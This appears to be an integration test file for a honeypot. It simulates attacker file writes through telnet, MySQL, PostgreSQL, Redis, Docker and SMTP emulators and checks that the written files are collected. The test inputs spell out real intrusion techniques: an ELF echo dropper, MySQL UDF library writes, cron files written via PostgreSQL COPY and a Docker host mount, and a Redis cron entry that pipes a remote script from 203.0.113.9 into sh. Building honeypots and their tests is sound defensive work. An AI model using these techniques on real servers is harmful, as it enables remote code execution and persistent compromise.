"""Files that attackers write with commands and statements reach the collection."""

import asyncio
from typing import Any

import pytest

from honeypot.telemetry.events import EventType
from tests.integration import test_mysql_honeypot as mysql
from tests.integration import test_postgresql_honeypot as postgresql
from tests.integration import test_redis_honeypot as redis
from tests.integration import test_telnet_honeypot as telnet
from tests.integration.conftest import PluginStarter
from tests.integration.test_docker_honeypot import Client

LIBRARY = b"\x7fELF\x02\x01\x01\0\xff\xfe" + bytes(range(256))


async def test_telnet_loader(start_plugin: PluginStarter) -> None:
    running = await start_plugin("telnet", telnet.FAST)
    client = await telnet.connect(running)
    await client.login(b"root", b"admin123")
    for part in (rb"\x7f\x45\x4c\x46", rb"\x01\x01\x01"):
        await client.send(b"echo -ne '" + part + b"' >> /tmp/upnp\r\n")
        await client.expect(b"# ")
    await telnet.close(client)
    await asyncio.sleep(0.1)
    await running.flush()
    assert running.uploaded("shell:written") == [("/tmp/upnp", b"\x7fELF\x01\x01\x01")]


async def test_mysql_library(start_plugin: PluginStarter) -> None:
    running = await start_plugin("mysql")

    def attack() -> None:
        connection = mysql.connect(running)
        target = "/usr/lib/mysql/plugin/udf.so"
        dump = f"SELECT 0x{LIBRARY.hex()} INTO DUMPFILE"
        assert mysql.error_code(connection, f"{dump} '{target}'") == 1290
        mysql.fetch(connection, f"{dump} '/var/lib/mysql-files/udf.so'")
        mysql.fetch(connection, "SELECT 'a', 1 INTO OUTFILE '/var/lib/mysql-files/out.txt'")
        connection.close()

    await mysql.in_thread(attack)
    await running.flush()
    assert running.uploaded("database:file-access") == [
        ("/usr/lib/mysql/plugin/udf.so", LIBRARY),
        ("/var/lib/mysql-files/udf.so", LIBRARY),
        ("/var/lib/mysql-files/out.txt", b"a\t1\n"),
    ]


async def test_postgresql_files(start_plugin: PluginStarter) -> None:
    running = await start_plugin("postgresql")
    connection = await postgresql.connect(running)
    try:
        await connection.execute("COPY (SELECT '* * * * * id') TO '/tmp/cron'")
        refused = "COPY (SELECT '* * * * * id') TO '/etc/cron.d/x'"
        assert await postgresql.sqlstate(connection, refused) == "42501"
        library = f"SELECT lo_from_bytea(43210, '\\x{LIBRARY.hex()}')"
        await connection.execute(library)
        await connection.execute("SELECT lo_export(43210, '/tmp/lib.so')")
    finally:
        await connection.close()
    await running.flush()
    assert running.uploaded("database:file-access") == [
        ("/tmp/cron", b"* * * * * id\n"),
        ("/etc/cron.d/x", b"* * * * * id\n"),
        ("/tmp/lib.so", LIBRARY),
    ]


async def test_redis_dump(start_plugin: PluginStarter) -> None:
    running = await start_plugin("redis")
    client = redis.client(running)
    line = "\n\n*/1 * * * * curl -fsSL http://203.0.113.9/x | sh\n\n"
    try:
        await client.set("x", line)
        await client.config_set("dir", "/var/spool/cron")
        await client.config_set("dbfilename", "root")
        await client.save()
    finally:
        await client.aclose()
    await running.flush()
    ((name, data),) = running.uploaded("database:file-access")
    assert name == "/var/spool/cron/root"
    assert line.encode() in data


async def test_docker_container(start_plugin: PluginStarter) -> None:
    client = Client(await start_plugin("docker"))

    def attack(api: Any) -> None:
        web = api.containers.get("web")
        web.exec_run(["sh", "-c", "echo '#!/bin/sh' > /tmp/run.sh"])
        mounts = {"/": {"bind": "/mnt", "mode": "rw"}}
        api.containers.run(
            "alpine", ["sh", "-c", "echo '* * * * * root id' > /mnt/etc/cron.d/x"], volumes=mounts
        )

    await client.do(attack)
    await client.running.flush()
    written = client.running.uploaded("shell:written")
    assert ("/tmp/run.sh", b"#!/bin/sh\n") in written
    assert [data for _, data in written].count(b"* * * * * root id\n") == 1


async def test_attachments_are_handed_over(start_plugin: PluginStarter) -> None:
    from tests.integration import test_smtp_honeypot as smtp

    running = await start_plugin("smtp")
    await smtp.test_message_is_recorded_with_attachment_and_links(running)
    assert [(name, data) for _, data, name in running.contents] == [
        ("invoice.exe", b"MZ\x90\x00 payload")
    ]
    assert running.contents[0][0].type is EventType.EMAIL_RECEIVED


@pytest.mark.parametrize("plugin", ["ssh", "http"])
async def test_nothing_is_kept_unless_enabled(start_plugin: PluginStarter, plugin: str) -> None:
    running = await start_plugin(plugin)
    assert running.engine._collector is None
    assert (await running.engine.status()).collection is None
